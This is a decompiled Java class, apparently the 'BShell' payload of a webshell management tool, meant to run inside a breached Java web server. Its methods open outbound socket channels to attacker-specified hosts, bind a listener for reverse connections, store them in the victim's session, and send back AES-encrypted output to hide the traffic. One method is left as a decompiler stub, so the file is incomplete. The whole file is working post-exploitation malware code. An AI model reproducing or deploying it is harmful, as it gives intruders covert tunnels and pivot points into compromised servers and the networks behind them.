package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.net.SocketAddress;
import java.nio.channels.ServerSocketChannel;
import java.nio.channels.SocketChannel;
import java.util.ArrayList;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class BShell implements Runnable {
    public static String action;
    public static String target;
    public static String type;
    public static String listenPort;
    private Object Request;
    private Object Response;
    private Object Session;

    public BShell() {
    }

    public BShell(Object session) {
        this.Session = session;
    }

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap();
        try {
            fillContext(obj);
            if (action.equals(AppConstants.ACTION_CREATE)) {
                createBShell();
                result.put("msg", target + "的BShell创建成功");
                result.put("status", "success");
            } else if (action.equals("listen")) {
                int listenPort2 = listenBShell();
                result.put("msg", listenPort2 + "");
                result.put("status", "success");
            } else if (action.equals(AppConstants.ACTION_LIST)) {
                result = listBShell();
            } else if (action.equals("listReverse")) {
                result = listReverseBShell();
            } else if (action.equals("close")) {
                closeBShell();
                result.put("status", "success");
                result.put("msg", "连接到【" + target + "】的BShell已关闭。");
            } else if (action.equals("stopReverse")) {
                ServerSocketChannel serverSocketChannel = (ServerSocketChannel) sessionGetAttribute(this.Session, "BShell_serverSocketChannel");
                if (serverSocketChannel != null) {
                    serverSocketChannel.close();
                    sessionRemoveAttribute(this.Session, "BShell_serverSocketChannel");
                }
                sessionRemoveAttribute(this.Session, "BShell_listenPort");
                sessionSetAttribute(this.Session, "BShell_listen", "false");
                result.put("msg", listenPort + "");
                result.put("status", "success");
            } else if (action.equals("clear")) {
                result = clearBShell();
            } else {
                result.put("msg", "no action");
                result.put("status", "success");
            }
        } catch (Exception e) {
            e.printStackTrace();
            result.put("msg", e.getMessage());
            result.put("status", "fail");
        }
        try {
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            Method write = so.getClass().getMethod("write", byte[].class);
            write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            return true;
        } catch (Exception e2) {
            e2.printStackTrace();
            return true;
        }
    }

    /**
     * 列出 listBShell 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private Map<String, String> listBShell() throws Exception {
        Map<String, String> result = new HashMap<>();
        Enumeration<String> keys = sessionGetAttributeNames(this.Session);
        List<Map<String, String>> objArr = new ArrayList<>();
        while (keys.hasMoreElements()) {
            String key = keys.nextElement();
            if (key.startsWith("BShell_Forward_")) {
                SocketChannel socketChannel = (SocketChannel) sessionGetAttribute(this.Session, key);
                Map<String, String> obj = new HashMap<>();
                obj.put("target", key.replace("BShell_Forward_", ""));
                obj.put("status", socketChannel.isConnected() + "");
                objArr.add(obj);
            } else if (key.startsWith("BShell_Reverse_")) {
                SocketChannel socketChannel2 = (SocketChannel) sessionGetAttribute(this.Session, key);
                Map<String, String> obj2 = new HashMap<>();
                obj2.put("target", key.replace("BShell_Reverse_", ""));
                obj2.put("status", socketChannel2.isConnected() + "");
                objArr.add(obj2);
            }
        }
        result.put("status", "success");
        result.put("msg", buildJsonArray(objArr, true));
        return result;
    }

    /**
     * 列出 listReverseBShell 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private Map<String, String> listReverseBShell() throws Exception {
        Map<String, String> result = new HashMap<>();
        Enumeration<String> keys = sessionGetAttributeNames(this.Session);
        List<Map<String, String>> objArr = new ArrayList<>();
        while (keys.hasMoreElements()) {
            String key = keys.nextElement();
            if (key.startsWith("BShell_Reverse_")) {
                SocketChannel socketChannel = (SocketChannel) sessionGetAttribute(this.Session, key);
                Map<String, String> obj = new HashMap<>();
                obj.put("target", key.replace("BShell_Reverse_", ""));
                obj.put("status", socketChannel.isConnected() + "");
                objArr.add(obj);
            }
        }
        result.put("status", "success");
        result.put("msg", buildJsonArray(objArr, true));
        return result;
    }

    /**
     * 关闭 closeBShell 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void closeBShell() throws Exception {
        String direction = "Forward";
        if (!type.equals("0") && !type.equals("1") && (type.equals("2") || type.equals("3"))) {
            direction = "Reverse";
        }
        String key = String.format("BShell_%s_%s", direction, target);
        SocketChannel socketChannel = (SocketChannel) sessionGetAttribute(this.Session, key);
        if (socketChannel != null) {
            socketChannel.close();
        }
        sessionRemoveAttribute(this.Session, key);
    }

    /*
        Code decompiled incorrectly, please refer to instructions dump.
        To view partially-correct code enable 'Show inconsistent code' option in preferences
    */
    /**
     * 关闭 closeReverseBShell 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws java.lang.Exception 调用过程中发生业务处理异常时抛出
     */
    private java.util.Map<java.lang.String, java.lang.String> closeReverseBShell() throws java.lang.Exception {
        /*
            Method dump skipped, instruction units count: 263
            To view this dump change 'Code comments level' option to 'DEBUG'
        */
        throw new UnsupportedOperationException("Method not decompiled: com.feishu.client.payload.java.BShell.closeReverseBShell():java.util.Map");
    }

    /**
     * 处理 clearBShell 业务逻辑。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private Map<String, String> clearBShell() throws Exception {
        Map<String, String> result = new HashMap<>();
        if (sessionGetAttribute(this.Session, "BShellList") != null) {
            sessionRemoveAttribute(this.Session, "BShellList");
        }
        result.put("status", "success");
        result.put("msg", "BShell已清空。");
        return result;
    }

    /**
     * 构建 buildJsonArray 相关数据或状态。
     *
     * @param list list 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJsonArray(List<Map<String, String>> list, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append(AppConstants.LEFT_BRACKET);
        for (Map<String, String> entity : list) {
            sb.append(buildJson(entity, encode) + ",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("]");
        return sb.toString();
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        return base64encode(bos.toByteArray()).getBytes();
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String base64encode(byte[] data) throws Exception {
        String result;
        System.getProperty("java.version");
        try {
            getClass();
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, data);
        } catch (Throwable th) {
            getClass();
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, data);
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 列出 listenBShell 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws IOException 调用过程中发生业务处理异常时抛出
     */
    private int listenBShell() throws IOException {
        ServerSocketChannel serverSocketChannel = ServerSocketChannel.open();
        if (listenPort.equals("")) {
            serverSocketChannel.bind((SocketAddress) new InetSocketAddress("0.0.0.0", 0));
        } else {
            serverSocketChannel.bind((SocketAddress) new InetSocketAddress("0.0.0.0", Integer.parseInt(listenPort)));
        }
        int listenPort2 = serverSocketChannel.socket().getLocalPort();
        Map<String, Object> paramMap = new HashMap<>();
        paramMap.put("listenPort", Integer.valueOf(listenPort2));
        sessionSetAttribute(this.Session, "BShell_listenPort", Integer.valueOf(listenPort2));
        sessionSetAttribute(this.Session, "BShell_serverSocketChannel", serverSocketChannel);
        sessionSetAttribute(this.Session, "BShell_listen", "true");
        serverSocketChannel.socket().setReuseAddress(true);
        new Thread(new BShell(this.Session)).start();
        return listenPort2;
    }

    /**
     * 创建 createBShell 相关数据或状态。
     *
     * @throws IOException 调用过程中发生业务处理异常时抛出
     */
    private void createBShell() throws IOException {
        SocketChannel bShellSocketChannel = SocketChannel.open();
        bShellSocketChannel.connect(new InetSocketAddress(target.split(":")[0], Integer.parseInt(target.split(":")[1])));
        bShellSocketChannel.configureBlocking(true);
        String key = "BShell_" + target;
        sessionSetAttribute(this.Session, key, bShellSocketChannel);
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        try {
            ServerSocketChannel serverSocketChannel = (ServerSocketChannel) sessionGetAttribute(this.Session, "BShell_serverSocketChannel");
            while (!sessionGetAttribute(this.Session, "BShell_listen").equals("false")) {
                try {
                    SocketChannel socketChannel = serverSocketChannel.accept();
                    String remoteIp = socketChannel.socket().getInetAddress().getHostAddress();
                    String remotePort = socketChannel.socket().getPort() + "";
                    sessionSetAttribute(this.Session, "BShell_Reverse_" + remoteIp + ":" + remotePort, socketChannel);
                } catch (Exception e) {
                }
            }
            try {
                serverSocketChannel.close();
                sessionRemoveAttribute(this.Session, "BShell_serverSocketChannel");
                Enumeration<String> keys = sessionGetAttributeNames(this.Session);
                while (keys.hasMoreElements()) {
                    String key = keys.nextElement();
                    if (key.startsWith("BShell_Reverse_")) {
                        ((SocketChannel) sessionGetAttribute(this.Session, key)).close();
                        sessionRemoveAttribute(this.Session, key);
                    }
                }
            } catch (Exception e2) {
            }
        } catch (Exception e3) {
        }
    }

    /**
     * 处理 str2map 业务逻辑。
     *
     * @param params params 参数
     * @return 处理后的结果数据
     */
    private Map<String, String> str2map(String params) {
        Map<String, String> paramsMap = new HashMap<>();
        for (String line : params.split(StaticUtils.EOL_LF)) {
            paramsMap.put(line.split("\\^")[0], line.split("\\^")[1]);
        }
        return paramsMap;
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionGetAttributeNames 业务逻辑。
     *
     * @param session session 参数
     * @return 处理后的结果数据
     */
    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration) session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionRemoveAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     */
    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception e) {
        }
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }
}
